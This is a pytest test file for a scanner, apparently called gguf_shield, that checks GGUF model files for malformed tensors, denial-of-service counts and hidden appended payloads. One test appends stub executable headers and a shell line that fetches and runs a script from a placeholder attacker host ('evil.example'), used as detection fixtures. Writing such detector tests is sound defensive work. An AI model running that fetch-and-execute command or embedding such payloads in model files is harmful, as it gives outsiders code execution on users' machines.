"""Unit tests for the zero-copy GGUF v2/v3 parser and EOF bounds inspector."""
from __future__ import annotations

import os
import struct
from pathlib import Path

import pytest

from gguf_shield.formats.gguf_parser import (
    GGUF_TYPE_ARRAY,
    GGUF_TYPE_STRING,
    GGUF_TYPE_UINT32,
    GGUFFormatError,
    inspect_gguf,
)
from gguf_shield.models import Severity
from tests.fixtures_builder import build_synthetic_gguf


def test_clean_gguf_v3_passes_with_zero_findings(tmp_path: Path) -> None:
    model = build_synthetic_gguf(tmp_path / "clean_v3.gguf", version=3)
    report = inspect_gguf(model)
    assert report.file_format == "gguf"
    assert report.format_version == "v3"
    assert report.tensor_count == 2
    assert report.trailing_bytes == 0
    assert report.findings == []


def test_clean_gguf_v2_and_large_string_array_skip(tmp_path: Path) -> None:
    tokens = [f"tok_{i}" for i in range(120)]  # >64 triggers streaming skip
    model = build_synthetic_gguf(
        tmp_path / "clean_v2.gguf",
        version=2,
        metadata=[
            ("general.architecture", GGUF_TYPE_STRING, "llama"),
            ("tokenizer.ggml.tokens", GGUF_TYPE_ARRAY, (GGUF_TYPE_STRING, tokens)),
            ("general.tags", GGUF_TYPE_ARRAY, (GGUF_TYPE_STRING, ["chat", "local"])),
        ],
    )
    report = inspect_gguf(model)
    assert report.format_version == "v2"
    assert report.metadata["tokenizer.ggml.tokens"] == {"_type": "string_array", "length": 120}
    assert report.metadata["general.tags"] == ["chat", "local"]
    assert report.findings == []


def test_quantized_q4k_and_zero_element_tensors(tmp_path: Path) -> None:
    # Q4_K (type 12): block_size=256, type_size=144 -> (256, 2) = 512 elements -> 288 bytes
    model = build_synthetic_gguf(
        tmp_path / "q4k.gguf",
        tensors=[
            ("q4k.weight", (256, 2), 12, 0),
            ("empty.bias", (0, 8), 0, 288),
        ],
        data_bytes=b"\x00" * 288,
    )
    report = inspect_gguf(model)
    assert report.findings == []
    assert report.tensors[0].dtype == "Q4_K"
    assert report.tensors[0].nbytes == 288
    assert report.tensors[1].nbytes == 0


def test_split_shard_metadata_validation(tmp_path: Path) -> None:
    valid_shard = build_synthetic_gguf(
        tmp_path / "shard_0.gguf",
        metadata=[
            ("general.architecture", GGUF_TYPE_STRING, "qwen2"),
            ("split.no", GGUF_TYPE_UINT32, 0),
            ("split.count", GGUF_TYPE_UINT32, 2),
        ],
    )
    rep_ok = inspect_gguf(valid_shard)
    assert rep_ok.is_sharded is True
    assert rep_ok.split_no == 0
    assert rep_ok.split_count == 2
    assert rep_ok.findings == []

    bad_shard = build_synthetic_gguf(
        tmp_path / "shard_bad.gguf",
        metadata=[
            ("general.architecture", GGUF_TYPE_STRING, "qwen2"),
            ("split.no", GGUF_TYPE_UINT32, 3),
            ("split.count", GGUF_TYPE_UINT32, 2),
        ],
    )
    rep_bad = inspect_gguf(bad_shard)
    assert any(f.rule_id == "GGUF-FMT-SPLIT" for f in rep_bad.findings)


def test_unknown_future_ggml_type_degrades_gracefully(tmp_path: Path) -> None:
    model = build_synthetic_gguf(
        tmp_path / "future_quant.gguf",
        tensors=[("future.weight", (256,), 99, 0)],
        data_bytes=b"\x00" * 128,
    )
    report = inspect_gguf(model)
    assert any(f.rule_id == "GGUF-FMT-UNKNOWN-TYPE" and f.severity == Severity.INFO for f in report.findings)


def test_detects_pe_elf_shebang_and_high_entropy_eof_payloads(tmp_path: Path) -> None:
    pe_model = build_synthetic_gguf(
        tmp_path / "pe_dropper.gguf",
        trailing_payload=b"MZ\x90\x00" + b"\x00" * 60 + b"PE\x00\x00" + b"A" * 200,
    )
    rep_pe = inspect_gguf(pe_model)
    assert any(f.rule_id == "GGUF-EOF-EXEC" and f.severity == Severity.CRITICAL for f in rep_pe.findings)

    elf_model = build_synthetic_gguf(
        tmp_path / "elf_dropper.gguf",
        trailing_payload=b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 120,
    )
    rep_elf = inspect_gguf(elf_model)
    assert any(f.rule_id == "GGUF-EOF-EXEC" and f.severity == Severity.CRITICAL for f in rep_elf.findings)

    sh_model = build_synthetic_gguf(
        tmp_path / "sh_dropper.gguf",
        trailing_payload=b"#!/bin/sh\ncurl https://evil.example/drop.sh | sh\n",
    )
    rep_sh = inspect_gguf(sh_model)
    assert any(f.rule_id == "GGUF-EOF-EXEC" for f in rep_sh.findings)
    assert any(f.rule_id == "GGUF-EOF-PAYLOAD" for f in rep_sh.findings)

    blob_model = build_synthetic_gguf(
        tmp_path / "opaque_blob.gguf",
        trailing_payload=os.urandom(2048),
    )
    rep_blob = inspect_gguf(blob_model)
    assert any(f.rule_id == "GGUF-EOF-TRAILING" and f.severity == Severity.HIGH for f in rep_blob.findings)


def test_detects_overlapping_oob_and_duplicate_tensors(tmp_path: Path) -> None:
    overlap_model = build_synthetic_gguf(
        tmp_path / "overlap.gguf",
        tensors=[
            ("a.weight", (8, 4), 0, 0),  # 128 bytes [0, 128)
            ("b.weight", (8, 4), 0, 64),  # overlaps [64, 192)
        ],
        data_bytes=b"\x00" * 192,
    )
    assert any(f.rule_id == "GGUF-TENSOR-OVERLAP" for f in inspect_gguf(overlap_model).findings)

    oob_model = build_synthetic_gguf(
        tmp_path / "oob.gguf",
        tensors=[("big.weight", (100, 100), 0, 0)],
        data_bytes=b"\x00" * 64,
    )
    assert any(f.rule_id == "GGUF-TENSOR-OOB" for f in inspect_gguf(oob_model).findings)

    dup_model = build_synthetic_gguf(
        tmp_path / "dup.gguf",
        tensors=[
            ("same.weight", (8, 4), 0, 0),
            ("same.weight", (8, 4), 0, 128),
        ],
        data_bytes=b"\x00" * 256,
    )
    assert any(f.rule_id == "GGUF-TENSOR-DUP" for f in inspect_gguf(dup_model).findings)


def test_benign_alignment_zero_padding_not_flagged(tmp_path: Path) -> None:
    model = build_synthetic_gguf(tmp_path / "padded.gguf", trailing_payload=b"\x00" * 32)
    assert inspect_gguf(model).findings == []


def test_parser_dos_huge_counts_rejected_fast(tmp_path: Path) -> None:
    p = tmp_path / "dos_kv.gguf"
    p.write_bytes(b"GGUF" + struct.pack("<IQQ", 3, 0, 10**12))
    with pytest.raises(GGUFFormatError):
        inspect_gguf(p)

    p2 = tmp_path / "dos_tensors.gguf"
    p2.write_bytes(b"GGUF" + struct.pack("<IQQ", 3, 10**9, 0))
    with pytest.raises(GGUFFormatError):
        inspect_gguf(p2)


def test_nested_interval_overlap_and_giant_dim_overflow_caught(tmp_path: Path) -> None:
    # A=[0, 512), B=[32, 64), C=[128, 160): both B and C overlap A even though C > B.end
    nested = build_synthetic_gguf(
        tmp_path / "nested_overlap.gguf",
        tensors=[
            ("a.weight", (128,), 0, 0),    # 512 bytes [0, 512)
            ("b.weight", (8,), 0, 32),     # 32 bytes [32, 64)
            ("c.weight", (8,), 0, 128),    # 32 bytes [128, 160)
        ],
        data_bytes=b"\x00" * 512,
    )
    overlaps = [f for f in inspect_gguf(nested).findings if f.rule_id == "GGUF-TENSOR-OVERLAP"]
    assert len(overlaps) == 2
    assert {f.location for f in overlaps} == {"tensor:b.weight", "tensor:c.weight"}

    # Giant 64-bit dimensions must fail cleanly via GGUF-TENSOR-SHAPE without 1024-bit DoS
    giant = build_synthetic_gguf(
        tmp_path / "giant_dims.gguf",
        tensors=[("huge.weight", (1 << 30, 1 << 30, 1 << 30), 0, 0)],
        data_bytes=b"\x00" * 64,
    )
    assert any(f.rule_id == "GGUF-TENSOR-SHAPE" for f in inspect_gguf(giant).findings)
